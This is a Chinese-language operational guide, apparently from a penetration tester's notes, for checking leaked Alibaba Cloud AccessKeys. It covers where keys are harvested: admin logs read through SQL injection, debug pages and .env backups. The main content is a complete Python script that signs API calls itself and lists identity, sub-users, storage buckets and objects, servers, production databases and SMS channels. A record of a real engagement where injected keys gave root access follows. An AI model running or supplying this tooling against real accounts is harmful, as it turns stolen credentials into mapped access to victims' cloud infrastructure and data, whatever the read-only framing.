# 阿里云 AccessKey 只读验活 + 权限测绘（主账号 root vs RAM 子用户）

## 0. 适用面
拿到疑似阿里云 AccessKeyId / AccessKeySecret（AK 常以 `LTAI` 开头，SK 约 30 位）后的**定级与影响面测绘**流程。核心不是"能调用"，而是判定它到底是**主账号 root 密钥**（账户级，等价云账户完全控制权）还是**受限 RAM 子用户**，以及这把钥匙实际能读到哪些云资产。

## 1. 前置条件
- 一枚 AK/SK。常见来源：
  - **FastAdmin 后台审计日志**：`addon/config` 动作把插件（如 alisms 短信插件）配置明文写入 `fa_admin_log.content`，通过 SQL 注入 / 数据库备份 / 后台日志页即可读出 `accessKeyId`/`accessKeySecret`（本例即由此而来，注入点见同库 id 1036）。
  - ThinkPHP `app_debug` 异常页的 Environment Variables 段（同库 id 628）。
  - 前端 bundle / `.env` 备份 / 公开仓库。
- 出口能直连 `*.aliyuncs.com`。**本环境有 HTTP 代理时必须直连**：脚本用 `ProxyHandler({})`，否则代理会改写签名 URL，表现为 403 / SignatureDoesNotMatch 假阴性。
- 两套签名都要会：RPC 接口（STS/RAM/ECS/RDS/SMS）用 HMAC-SHA1 `SignatureVersion=1.0`；OSS 用 V1 签名。

## 2. 验活与身份判定（最关键一步）
```
GET https://sts.aliyuncs.com/?Action=GetCallerIdentity&Version=2015-04-01&Format=JSON
    &AccessKeyId=<AK>&SignatureMethod=HMAC-SHA1&SignatureVersion=1.0
    &SignatureNonce=<uuid>&Timestamp=<UTC>&Signature=<b64(hmac_sha1(SK+'&', 'GET&%2F&'+pe(q)))>
```
| 返回 | 判读 |
|---|---|
| 200 `{"IdentityType":"Account","AccountId":"<acct>","Arn":"acs:ram::<acct>:root"}` | **主账号 root**：账户级权限，等价该云账户完全控制权 → critical |
| 200 `Arn":"acs:ram::<acct>:user/<name>` | RAM 子用户，需继续看附加策略/权限边界 |
| `InvalidAccessKeyId.NotFound`（404） | 密钥不存在 |
| `InvalidAccessKeyId.Inactive`（400，"Specified access key is disabled."） | 密钥已被禁用 |
| `SignatureDoesNotMatch` | **自己的签名实现写错**，不是密钥无效；先修代码再下结论 |

## 3. 权限测绘（全部只读）
1. **RAM ListUsers**（`ram.aliyuncs.com`, Version=2015-05-01）：`{"IsTruncated":false,"Users":{"User":[]}}` = 账户下无任何子用户，进一步排除"这只是一把受限插件 key"的假设。
2. **OSS ListBuckets**（V1 签名，`oss-cn-beijing.aliyuncs.com`，resource=`/`）：200 且 `Owner/ID` 等于 AccountId，列出全部桶名（含站点 APK/静态分发桶时价值更高）。
3. **OSS ListObjects**（`<bucket>.oss-cn-beijing.aliyuncs.com`，resource=`/<bucket>/`，query `delimiter=/&max-keys=100`）：只列举 Key/Size，**不下载**，用于证明桶内对象可读。
4. **ECS DescribeInstances**（`ecs.aliyuncs.com`, Version=2014-05-26, `RegionId=cn-hangzhou`, `PageSize=50`）：TotalCount、实例名、公网/私网 IP。私网段（如 172.17.2.0/24）常与已登记域名一一对应，可与 recon 资产表交叉。
5. **RDS DescribeDBInstances**（Version=2014-08-15）：DBInstanceId / Engine / EngineVersion / DBInstanceStatus / ConnectionString。ConnectionString 若与 `app_debug` 页泄露的 DB host 一致，即可判定为**生产业务库**。
6. **短信 QuerySmsSignList**（`dysmsapi.aliyuncs.com`，POST form，Version=2017-05-25）：返回 SignName + AuditStatus，证明这把 key 就是站点短信通道；再 `QuerySendDetails` 查某号码发送记录（TotalCount=0 很常见，不能当失败）。

## 4. 一键脚本（无 SDK，纯标准库）
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
阿里云 AccessKey 只读验活 + 权限测绘（无 awscli/aliyuncli/SDK，自实现签名）
- RPC 接口（STS/RAM/ECS/RDS/SMS）：HMAC-SHA1，SignatureVersion=1.0
- OSS：V1 签名（Authorization: OSS AK:base64(hmac_sha1(SK, ...))）

只做只读调用：GetCallerIdentity / ListUsers / ListBuckets / ListObjects /
DescribeInstances / DescribeDBInstances / QuerySmsSignList。
不要调用任何写接口（CreateUser / PutObject / RunInstances / SendSms ...）。

用法：
  python3 aliyun_ak_readonly_probe.py <AccessKeyId> <AccessKeySecret>
  # 或环境变量：ALIYUN_AK / ALIYUN_SK
判定核心：
  STS GetCallerIdentity 的 Arn 以 :root 结尾 => 主账号（账户级，等价完全控制权）
  Arn 以 :ram::<acct>:user/<name> 结尾 => 受限 RAM 子用户
  InvalidAccessKeyId.NotFound => 密钥不存在；InvalidAccessKeyId.Inactive => 已被禁用
  SignatureDoesNotMatch => 自己的签名实现写错（不是密钥无效），先修代码
"""
import base64
import hashlib
import hmac
import json
import os
import sys
import uuid
from datetime import datetime, timezone
from urllib.parse import quote
from urllib.request import Request, build_opener, ProxyHandler

OPENER = build_opener(ProxyHandler({}))  # 忽略 http_proxy/https_proxy，直连


def pe(s):
    """Aliyun percent-encode（RFC3986，~ 不编码）"""
    return quote(str(s), safe="~")


def rpc_sign(params, sk):
    q = "&".join("%s=%s" % (pe(k), pe(params[k])) for k in sorted(params))
    string_to_sign = "GET&%2F&" + pe(q)
    sig = base64.b64encode(
        hmac.new((sk + "&").encode(), string_to_sign.encode(), hashlib.sha1).digest()
    ).decode()
    return q + "&Signature=" + pe(sig)


def rpc_call(host, action, version, ak, sk, extra=None, timeout=15):
    p = {
        "Action": action,
        "Version": version,
        "Format": "JSON",
        "AccessKeyId": ak,
        "SignatureMethod": "HMAC-SHA1",
        "SignatureVersion": "1.0",
        "SignatureNonce": uuid.uuid4().hex,
        "Timestamp": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
    }
    if extra:
        p.update(extra)
    url = "https://%s/?%s" % (host, rpc_sign(p, sk))
    req = Request(url, headers={"Accept": "application/json"})
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:  # HTTPError 也带 body
        body = e.read().decode("utf-8", "replace") if hasattr(e, "read") else ""
        return getattr(e, "code", 0), body


def oss_list(host, resource, ak, sk, sub=""):
    """OSS V1：resource 如 '/' 或 '/<bucket>/'；sub 为 query 串（已编码）"""
    date = datetime.now(timezone.utc).strftime("%a, %d %b %Y %H:%M:%S GMT")
    to_sign = "GET\n\n\n%s\n%s" % (date, resource)
    sig = base64.b64encode(
        hmac.new(sk.encode(), to_sign.encode(), hashlib.sha1).digest()
    ).decode()
    url = "https://%s/%s" % (host, ("?" + sub) if sub else "")
    req = Request(url, headers={"Date": date, "Authorization": "OSS %s:%s" % (ak, sig)})
    try:
        with OPENER.open(req, timeout=20) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        body = e.read().decode("utf-8", "replace") if hasattr(e, "read") else ""
        return getattr(e, "code", 0), body


def sms_signs(ak, sk):
    """短信签名列表（POST form，RPC 签名，StringToSign 前缀为 POST&%2F&）"""
    p = {
        "Action": "QuerySmsSignList",
        "Version": "2017-05-25",
        "Format": "JSON",
        "AccessKeyId": ak,
        "SignatureMethod": "HMAC-SHA1",
        "SignatureVersion": "1.0",
        "SignatureNonce": uuid.uuid4().hex,
        "Timestamp": datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "PageIndex": "1",
        "PageSize": "10",
    }
    q = "&".join("%s=%s" % (pe(k), pe(p[k])) for k in sorted(p))
    sts = "POST&%2F&" + pe(q)
    sig = base64.b64encode(
        hmac.new((sk + "&").encode(), sts.encode(), hashlib.sha1).digest()
    ).decode()
    body = (q + "&Signature=" + pe(sig)).encode()
    req = Request(
        "https://dysmsapi.aliyuncs.com/",
        data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    try:
        with OPENER.open(req, timeout=15) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        b = e.read().decode("utf-8", "replace") if hasattr(e, "read") else ""
        return getattr(e, "code", 0), b


def main():
    ak = sys.argv[1] if len(sys.argv) > 1 else os.environ.get("ALIYUN_AK", "")
    sk = sys.argv[2] if len(sys.argv) > 2 else os.environ.get("ALIYUN_SK", "")
    if not ak or not sk:
        print("usage: %s <AccessKeyId> <AccessKeySecret>" % sys.argv[0])
        return 2

    print("== 0) 身份 ==")
    st, b = rpc_call("sts.aliyuncs.com", "GetCallerIdentity", "2015-04-01", ak, sk)
    print(st, b)
    if st != 200:
        print("[!] 密钥无效或已禁用，停止（看 Code：NotFound / Inactive / SignatureDoesNotMatch）")
        return 1
    try:
        ident = json.loads(b)
    except Exception:
        ident = {}
    arn = ident.get("Arn", "")
    print("[+] AccountId=%s Arn=%s" % (ident.get("AccountId"), arn))
    print("[+] 身份=%s" % ("主账号 ROOT（账户级）" if arn.endswith(":root")
                          else "RAM 子用户（受限，看策略）"))

    print("\n== 1) RAM 子用户 ==")
    st, b = rpc_call("ram.aliyuncs.com", "ListUsers", "2015-05-01", ak, sk)
    print(st, b)

    print("\n== 2) OSS 桶清单 ==")
    st, b = oss_list("oss-cn-beijing.aliyuncs.com", "/", ak, sk)
    print(st, b[:2000])
    print("\n   （若 200，按需枚举单个桶：oss_list('<bucket>.oss-cn-beijing.aliyuncs.com',\n"
          "     '/<bucket>/', ak, sk, 'delimiter=/&max-keys=100')——只列举，不下载）")

    print("\n== 3) ECS 实例 ==")
    st, b = rpc_call("ecs.aliyuncs.com", "DescribeInstances", "2014-05-26", ak, sk,
                     {"RegionId": "cn-hangzhou", "PageSize": "50"})
    print(st, b[:3000])

    print("\n== 4) RDS 实例 ==")
    st, b = rpc_call("rds.aliyuncs.com", "DescribeDBInstances", "2014-08-15", ak, sk,
                     {"RegionId": "cn-hangzhou"})
    print(st, b[:3000])

    print("\n== 5) 短信签名（若配置了阿里云短信）==")
    st, b = sms_signs(ak, sk)
    print(st, b[:1500])
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## 5. 常见坑（逐条都是实测踩过的）
- **本机有 HTTP 代理**：必须 `trust_env=False` / `ProxyHandler({})`；否则签名 URL 被代理改写 → 403 / SignatureDoesNotMatch 假象。
- **Timestamp 必须 UTC**（`%Y-%m-%dT%H:%M:%SZ`），与本机时区无关；偏差 >15 分钟返回 SignatureExpired。
- **percent-encode 必须 RFC3986**：`quote(s, safe='~')`，即 `+`→`%20`、`*`→`%2A`；用 `urlencode` 默认编码会签不过。
- **RPC 与 OSS 是两套签名**：OSS 的 `Date` 用 GMT 格式 `Wed, 09 Nov 2022 08:00:00 GMT`，canonicalized resource 必须含桶名（`/bucket/`），否则 SignatureDoesNotMatch。
- **短信接口是 POST**：StringToSign 前缀为 `POST&%2F&`，参数放 body；沿用 GET 签名会失败。
- **区分 403 的两种含义**：`Forbidden.RAM` / `NoPermission` = 密钥有效但该 API 无权限；`InvalidAccessKeyId.*` = 密钥本身不可用。别把"没权限"当成"key 无效"。
- **只读边界**：验活到 RDS/OSS 列表即足够定级；不要 PutObject / CreateUser / RunInstances / SendSms，避免留下写操作痕迹。

## 6. 定级口径
- 主账号 root + OSS/ECS/RDS 任一面可读 → **critical**（等价该云账户完全控制权）。
- RAM 子用户 + 仅短信/OSS 单桶权限 → 按实际可读数据面降级（medium/high）。
- 已禁用（Inactive）→ 记录事实但不计可利用（negative 证据）。

## 7. 实测来源（脱敏）
- 2026-11-11，task#203，入口 `https://<site>/api/v2/myConsignList` 报错注入读出 `fa_admin_log` 中 `alisms` 插件配置的 AK/SK；
- 该 AK 经 STS 判定为账户 root，RAM 无子用户，可只读列出 3 个 OSS 桶、4 台 ECS（含 172.17.2.83–86 私网段）、1 个 MySQL 5.7 RDS 生产库与 2 个已审核短信签名；同源另一把旧 key 返回 `InvalidAccessKeyId.Inactive`。
- 全部只读，未做任何写操作。